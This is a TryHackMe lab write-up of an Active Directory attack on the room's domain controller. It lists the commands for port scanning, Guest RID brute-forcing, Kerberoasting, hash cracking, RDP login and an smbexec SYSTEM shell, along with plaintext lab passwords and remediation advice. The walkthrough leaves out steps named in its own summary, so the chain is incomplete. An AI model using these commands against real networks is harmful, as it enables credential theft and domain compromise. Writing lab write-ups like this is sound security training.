#  TryHackMe: Operation Endgame Write-up

![Room Banner](PoC/63c131e50a24c3005eb34678-1716506240703.png)

## 📋 Room Information
- **Platform:** TryHackMe
- **Room Name:** Operation Endgame
- **Difficulty:** Hard
- **Category / Domain:** Active Directory Exploitation
- **Author:** MD.SYFUL HAQUE
- **Tools Used:** `RustScan` | `Nmap` | `enum4linux-ng` | `NetExec (nxc)` | `ldapsearch` | `Impacket` | `bloodyAD` | `BloodHound` | `John the Ripper` | `Hashcat` | `xFreeRDP`
---

## 🎯 Scenario & Objective
The primary objective of this challenge is to identify misconfigurations within an **Active Directory (`thm.local`)** environment and escalate privileges step-by-step to gain full control over the **Domain Controller (`ad.thm.local`)**.

---

## 📋 Executive Summary
An internal penetration test was conducted against the `thm.local` domain to identify privilege escalation paths. Initial access was achieved via anonymous SMB/LDAP enumeration and Kerberoasting using Guest privileges, followed by password spraying and a `GenericWrite` ACL abuse (`Targeted Kerberoasting`) to compromise a privileged user. Hardcoded credentials discovered in a local PowerShell script (`C:\Scripts\syncer.ps1`) ultimately led to full **Domain Controller** compromise.



## 🛠️ Tools Used
* **Enumeration:** `RustScan`, `Nmap`, `enum4linux-ng`, `NetExec (nxc)` / `CrackMapExec`, `ldapsearch`
* **Exploitation & Dumping:** `Impacket` (`GetNPUsers.py`, `GetUserSPNs.py`, `smbexec.py`), `bloodyAD`
* **Analysis & Cracking:** `BloodHound`, `John the Ripper` / `Hashcat`
* **Access:** `xFreeRDP`

---

## 🚀 Attack Chain & Walkthrough

### 1. Initial Enumeration
Port Scan

First, scan the target machine using `RustScan` and `Nmap` to identify open ports and running services.
```bash
rustscan -a 10.49.130.208 --ulimit 5000 -- -A -sS -sV -sC -oN scan_results.txt 
```
```bash
nmap -sS -sV -sC -vv -T5 10.49.130.208 -oN scan.txt -A
```
***Output***

```bash
PORT     STATE SERVICE           REASON          VERSION
53/tcp   open  domain?           syn-ack ttl 126
80/tcp   open  http              syn-ack ttl 126 Microsoft-IIS/10.0
|_http-server-header: Microsoft-IIS/10.0
88/tcp   open  kerberos-sec?     syn-ack ttl 126
135/tcp  open  msrpc?            syn-ack ttl 126
139/tcp  open  netbios-ssn?      syn-ack ttl 126
389/tcp  open  ldap?             syn-ack ttl 126
443/tcp  open  https?            syn-ack ttl 126
445/tcp  open  microsoft-ds?     syn-ack ttl 126
464/tcp  open  kpasswd5?         syn-ack ttl 126
593/tcp  open  ncacn_http        syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ldapssl?          syn-ack ttl 126
3268/tcp open  globalcatLDAP?    syn-ack ttl 126
3269/tcp open  globalcatLDAPssl? syn-ack ttl 126
3389/tcp open  ms-wbt-server?    syn-ack ttl 126
| ssl-cert: Subject: commonName=ad.thm.local
```

#### 📸 Proof of Concept (PoC):

 ![Nmap Scan](./PoC/Screenshot_1.png)
*Figure 1.1: Performing an initial Nmap scan to identify open ports and running services on the target host.*

 ![Nmap Scan](./PoC/Screenshot_2.png)
*Figure 1.2: Running Nmap service version detection (-sV) and default scripts (-sC) to enumerate Active Directory services.*
 
 ![Nmap Scan](./PoC/Screenshot_3.png)
*Figure 1.3: Reviewing additional open ports and Nmap script output confirming the target domain name (ad.thm.local).*


* **Findings:** The domain name is `thm.local`, and the Domain Controller is `ad.thm.local`.
* Enumerate valid domain users (`users.txt`) via SMB RID brute-forcing using Guest access:
```bash
nxc smb 10.49.130.208 -u 'guest' -p '' --rid-brute
```

* Add the target IP and domain names to `/etc/hosts` (`10.49.130.208 thm.local ad.thm.local`):
```bash
nano /etc/hosts
cat /etc/hosts
```
* Enumerate accessible SMB shares and verify anonymous/Guest LDAP binding:
```bash
nxc smb ad.thm.local -u 'guest' -p '' --shares
nxc ldap ad.thm.local -u 'guest' -p ''
```

---
#### 📸 Proof of Concept (PoC):

![SMB RID Brute-Force](./PoC/Screenshot_4.png)
*Figure 1.4: Enumerating Active Directory domain users and groups via SMB RID brute-forcing using NetExec (nxc).*

![Edit /etc/hosts using nano](./PoC/Screenshot_5.png)
*Figure 1.5: Adding the target domain controller IP and hostname (ad.thm.local) to the local /etc/hosts file for proper DNS resolution.*

![SMB Share Enumeration via Guest](./PoC/Screenshot_6.png)
*Figure 1.6: Enumerating accessible SMB shares on the target host using a Guest account via NetExec (nxc).*

![LDAP Anonymous/Guest Bind Check](./PoC/Screenshot_7.png)
*Figure 1.7: Testing for anonymous and Guest LDAP bind access on the domain controller using NetExec (nxc).*


### 2. Initial Access (Kerberoasting & Password Spraying)
Perform **Kerberoasting** using the Guest account to request Service Principal Name (SPN) tickets and extract hashes:
```bash
nxc ldap ad.thm.local -u 'guest' -p '' --kerberoasting kerberoastables.txt
```
*(Alternative using Impacket)*:
```bash
GetUserSPNs.py thm.local/guest -no-pass -dc-ip 10.49.130.208 -request -outputfile kerberoast.hashes
```

Crack the retrieved hash using `John the Ripper` with the `rockyou.txt` wordlist to recover the user credentials:
```bash
john kerberoastables.txt --wordlist=/usr/share/wordlists/rockyou.txt
john --show kerberoastables.txt
```

* Crack the retrieved hash using `John the Ripper` or `Hashcat` to recover the credentials for `CODY_ROY`:
  * **Username:** `CODY_ROY`
  * **Password:** `MKO)mko0`

* Extract all domain usernames using `cody_roy`'s credentials and save them to `users.txt` for password spraying:

```bash
nxc ldap ad.thm.local -u 'cody_roy' -p 'MKO)mko0' --users | grep "LDAP" | awk '{print \$5}' | grep -v "Share" | grep -v "Permissions" | grep -v -- "---" > users.txt
```


#### 📸 Proof of Concept (PoC):

![Kerberoasting via Guest Account](./PoC/Screenshot_8.png)

*Figure 2.1: Performing unauthenticated/Guest LDAP Kerberoasting using NetExec (nxc) to request and dump TGS service ticket hashes.*

![Kerberoasting Hash Cracked via John the Ripper](PoC/Screenshot_9.png)

*Figure 2.2: Cracking the Kerberoastable TGS hash using John the Ripper and rockyou.txt wordlist.*

![LDAP Domain User Enumeration using NetExec](PoC/Screenshot_12.png)

*Figure 2.3: Enumerating Active Directory domain users via LDAP using NetExec (nxc) and saving the parsed list to users.txt.*


### 3. Lateral Movement & Domain Admin Access (RDP to Domain Admin)
Install `xFreeRDP` (if not already installed) and log into the target machine via RDP using `jerri_lancaster`'s credentials:
```bash
apt install freerdp3-x11
xfreerdp /v:ad.thm.local /u:'jerri_lancaster' /p:'lovinlife!' /dynamic-resolution /clipboard /cert:ignore
```

* Finally, use `smbexec.py` with the compromised Domain Admin credentials to obtain a `SYSTEM` shell on the Domain Controller and read the root flag:
```bash
smbexec.py 'THM.LOCAL/SANFORD_DAUGHERTY:RESET_ASAP123@ad.thm.local'
```
```cmd
type C:\Users\Administrator\Desktop\flag.txt.txt
```

---

#### 📸 Proof of Concept (PoC):

![Establishing RDP Session using xfreerdp](PoC/Screenshot_13.png)

*Figure 3.1: Connecting to the target host via RDP using xfreerdp with valid credentials for user jerri_lancaster.*

![SYSTEM Shell via smbexec and Root Flag](PoC/Screenshot_14.png)

*Figure 3.2: Gaining semi-interactive SYSTEM shell via Impacket's smbexec.py and retrieving the Administrator flag.*

---


## 🛡️ Remediation
* **Disable Guest & Anonymous Access:** Restrict anonymous LDAP binds and disable SMB Guest authentication across the domain.
* **Enforce Strong Password Policies:** Use complex, unique passwords for service accounts and prevent password reuse across multiple domain users.
* **Eliminate Hardcoded Credentials:** Remove plaintext passwords from scripts and configuration files, opting for secure credential managers or Managed Service Accounts (gMSA).




## ⚠️ Disclaimer
> This write-up is documented strictly for educational purposes and authorized security research within the TryHackMe lab environment.










